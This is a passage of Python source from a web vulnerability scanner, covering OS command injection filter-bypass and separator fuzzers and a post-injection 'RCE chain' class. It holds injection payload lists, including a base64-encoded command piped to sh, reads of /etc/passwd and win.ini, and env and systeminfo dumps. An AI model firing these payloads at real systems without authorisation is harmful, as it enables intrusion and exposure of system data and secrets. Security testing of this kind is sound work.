        (";echo d2hvYW1p|base64 -d|sh",            "base64_whoami"),
        # String concatenation
        (";c'a't /etc/passwd",                     "concat_single_quote"),
        (';c"a"t /etc/passwd',                     "concat_double_quote"),
        # Separator variants
        (";id",                                    "separator_semicolon"),
        ("|id",                                    "separator_pipe"),
        ("||id",                                   "separator_or"),
        ("&&id",                                   "separator_and"),
        ("%0aid",                                  "separator_newline"),
        ("%0d%0aid",                               "separator_crlf"),
        ("`id`",                                   "separator_backtick"),
        ("$(id)",                                  "separator_subshell"),
    ]

    _SUCCESS_PATTERNS: List[Tuple[str, str]] = [
        (r"root:.*:0:0:",             "Critical"),
        (r"nobody:.*:65534:",         "Critical"),
        (r"uid=\d+\(",                "Critical"),
        (r"(?i)(gid=\d+)",            "Critical"),
        (r"(?i)command not found",    "Medium"),   # reveals command structure
        # KABUĞA ÖZGÜ sözdizimi hatası. Düz "syntax error" SQL motorlarının da
        # mesajıdır (SQLite "near ...: syntax error") → juice-shop'ta SQLi'li arama
        # parametresi sahte "OS Command Injection (Filter Bypass)" çıkıyordu (O7b).
        (r"(?i)syntax error near unexpected token|\b(?:ba|da|z)?sh: (?:-c: )?(?:line )?\d+: syntax error",
                                      "Medium"),   # reveals shell error
        (r"(?i)sh: \d+:",             "Medium"),   # shell line error
    ]

    def run(self, target: str, **kwargs) -> None:
        parsed = urlparse(target)
        params = parse_qsl(parsed.query)
        if not params:
            return

        baseline_resp = self.fetch_baseline(target, timeout=10)
        baseline_text = (baseline_resp.text or "") if baseline_resp else ""

        for param_name, _ in params:
            confirmed = False
            for payload, technique in self._BYPASS_PAYLOADS:
                if confirmed:
                    break  # parametre doğrulandı — kalan payload'lar boşa istek/WAF gürültüsü
                new_qs = [(p, v + payload if p == param_name else v) for p, v in params]
                t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
                try:
                    resp = self.session.get(t_url, timeout=REQUEST_TIMEOUT)
                    text = strip_reflections(resp.text or "", payload)
                except _requests.exceptions.RequestException:
                    continue

                for pattern, sev in self._SUCCESS_PATTERNS:
                    if re.search(pattern, text, re.I | re.S) and not re.search(
                        pattern, baseline_text, re.I | re.S
                    ):
                        if not _proves_execution(self.session, target, param_name, text):
                            break
                        self.report_finding(
                            vuln_type="OS Command Injection (Filter Bypass)",
                            url=target,
                            param=param_name,
                            payload=payload,
                            severity=sev,
                            evidence=(
                                f"Filter bypass confirmed via technique={technique}. "
                                f"Pattern matched: {pattern}"
                            ),
                            # _proves_execution geçti: komut çıktısı kesin, shell hatası güçlü işaret.
                            confidence="high" if sev == "Critical" else "medium",
                        )
                        # Yalnız komut ÇIKTISI (Critical) parametreyi kapatır; Medium
                        # (shell hata sızıntısı) sonrası daha güçlü kanıt aranmaya devam.
                        confirmed = sev == "Critical"
                        break


class CMDiCommandSeparatorFuzzer(BaseScanner):
    """
    Command separator fuzzer — tests classic, URL-encoded, double-encoded,
    and Windows CMD separator variants for every parameter.
    Single Responsibility: separator injection surface only.
    """

    name = "cmdi_separator"

    _SEPARATOR_PAYLOADS: List[Tuple[str, str]] = [
        # Unix plain
        ("; id",         "unix_semicolon"),
        ("| id",         "unix_pipe"),
        ("|| id",        "unix_or"),
        ("&& id",        "unix_and"),
        ("& id",         "unix_amp"),
        # URL-encoded
        ("%3B id",       "url_enc_semicolon"),
        ("%7C id",       "url_enc_pipe"),
        ("%0a id",       "url_enc_newline"),
        # Double-encoded
        ("%253B id",     "dbl_enc_semicolon"),
        ("%257C id",     "dbl_enc_pipe"),
        # Windows CMD
        ("& whoami",     "win_amp_whoami"),
        ("| whoami",     "win_pipe_whoami"),
        ("&& whoami",    "win_and_whoami"),
    ]

    # Yalnız gönderilen `id` / `whoami` komutlarının ÇIKTISI. Eski \broot\b /
    # www-data / SYSTEM desenleri passwd dosyasında ve "System" geçen sıradan
    # sayfalarda da eşleşiyordu (komut çalışmadan sahte Critical).
    _SUCCESS_PATTERNS: List[Tuple[str, str]] = [
        (r"uid=\d+\([^)]*\)\s+gid=\d+",            "Critical"),
        (r"(?i)nt authority\\\w+",                 "Critical"),
    ]

    def run(self, target: str, **kwargs) -> None:
        parsed = urlparse(target)
        params = parse_qsl(parsed.query)
        if not params:
            return

        baseline_resp = self.fetch_baseline(target, timeout=10)
        baseline_text = (baseline_resp.text or "") if baseline_resp else ""

        for param_name, original_value in params:
            confirmed = False
            for payload, technique in self._SEPARATOR_PAYLOADS:
                if confirmed:
                    break  # parametre doğrulandı — kalan ayırıcılar boşa istek
                injected_value = original_value + payload
                new_qs = [(p, injected_value if p == param_name else v) for p, v in params]
                t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
                try:
                    resp = self.session.get(t_url, timeout=REQUEST_TIMEOUT)
                    text = strip_reflections(resp.text or "", payload)
                except _requests.exceptions.RequestException:
                    continue

                for pattern, sev in self._SUCCESS_PATTERNS:
                    if re.search(pattern, text, re.I | re.S) and not re.search(
                        pattern, baseline_text, re.I | re.S
                    ):
                        self.report_finding(
                            vuln_type="OS Command Injection (Separator Fuzz)",
                            url=target,
                            param=param_name,
                            payload=payload,
                            severity=sev,
                            evidence=(
                                f"Command separator '{technique}' confirmed. "
                                f"Pattern matched: {pattern}"
                            ),
                        )
                        confirmed = True
                        break


# ---------------------------------------------------------------------------
# Plugin API
# ---------------------------------------------------------------------------

def run(
    url: str,
    session=None,
    results=None,
    debug: bool = False,
    urls: Optional[List[str]] = None,
    **kwargs,
) -> None:
    scanner = CmdiScanner(session=session, results=results, debug=debug)
    targets = urls or [url]
    scanner.run(targets[0], urls=targets, forms=kwargs.get("forms") or [])


# ===========================================================================
# Adım 5 — CMDI -> RCE Automation Chain
# ===========================================================================

class CMDIRCEChain:
    """
    Post-injection RCE chain: after CMDI is confirmed, extracts actual
    command output to prove exploitability beyond timing-based guesses.
    Single Responsibility: command output extraction only.
    Open/Closed: extend _UNIX_CMDS/_WIN_CMDS for new targets.
    """

    _INJECT_FMTS: List[Tuple[str, str]] = [
        ("; {cmd}",           "unix_semicolon"),
        ("| {cmd}",           "unix_pipe"),
        ("$({cmd})",          "unix_subshell"),
        ("`{cmd}`",           "unix_backtick"),
        ("%0a{cmd}",          "unix_newline"),
        ("%0d%0a{cmd}",       "unix_crlf_newline"),
        ("& {cmd}",           "win_amp"),
        ("| {cmd}",           "win_pipe"),
        ("&& {cmd}",          "win_ampamp"),
    ]

    _UNIX_CMDS: List[str] = [
        "id",
        "whoami",
        "uname -a",
        "cat /etc/passwd",
        "env",
        "hostname",
        "ip a 2>/dev/null || ifconfig",
    ]

    _WIN_CMDS: List[str] = [
        "whoami",
        "systeminfo",
        "ipconfig",
        "type C:\\Windows\\win.ini",
        "echo %USERNAME%",
    ]

    _OUTPUT_RE = re.compile(
        r"(?:uid=\d+\("
        r"|root:.*:0:0:"
        r"|Linux \S+"
        r"|Microsoft Windows"
        r"|\[extensions\]"          # win.ini
        r"|PROCESSOR_ARCHITECTURE"  # systeminfo
        r"|inet \d+\.\d+"           # ip a / ifconfig
        r"|www-data|apache|nginx"   # common web users
        r"|IP Address.*\d+\.\d+)",  # ipconfig
        re.I | re.S,
    )

    def extract(
        self,
        url: str,
        param: str,
        session: Any,
        baseline_text: str = "",
        timeout: int = 12,
    ) -> Optional[Dict[str, Any]]:
        """
        Try all inject formats × commands, return first result with real output.
        Returns None if no output can be extracted.
        """
        parsed = urlparse(url)
        qs = parse_qsl(parsed.query)

        for fmt, technique in self._INJECT_FMTS:
            for cmd in self._UNIX_CMDS + self._WIN_CMDS:
                payload = fmt.format(cmd=cmd)
                new_qs = [(p, v + payload if p == param else v) for p, v in qs]
                t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
                try:
                    resp = session.get(t_url, timeout=timeout)
                    text = resp.text or ""
                    m = self._OUTPUT_RE.search(text)
                    if m and m.group(0) not in baseline_text:
                        start = max(0, m.start() - 30)
                        end = min(len(text), m.end() + 250)
                        return {
                            "command": cmd,
                            "technique": technique,
                            "payload": payload,
                            "output_snippet": text[start:end].strip(),
                        }
                except Exception as _exc:
                    logger.debug(
                        "[CMDIRCEChain] request error (payload=%r): %r", payload[:60], _exc
                    )
                    continue
        return None
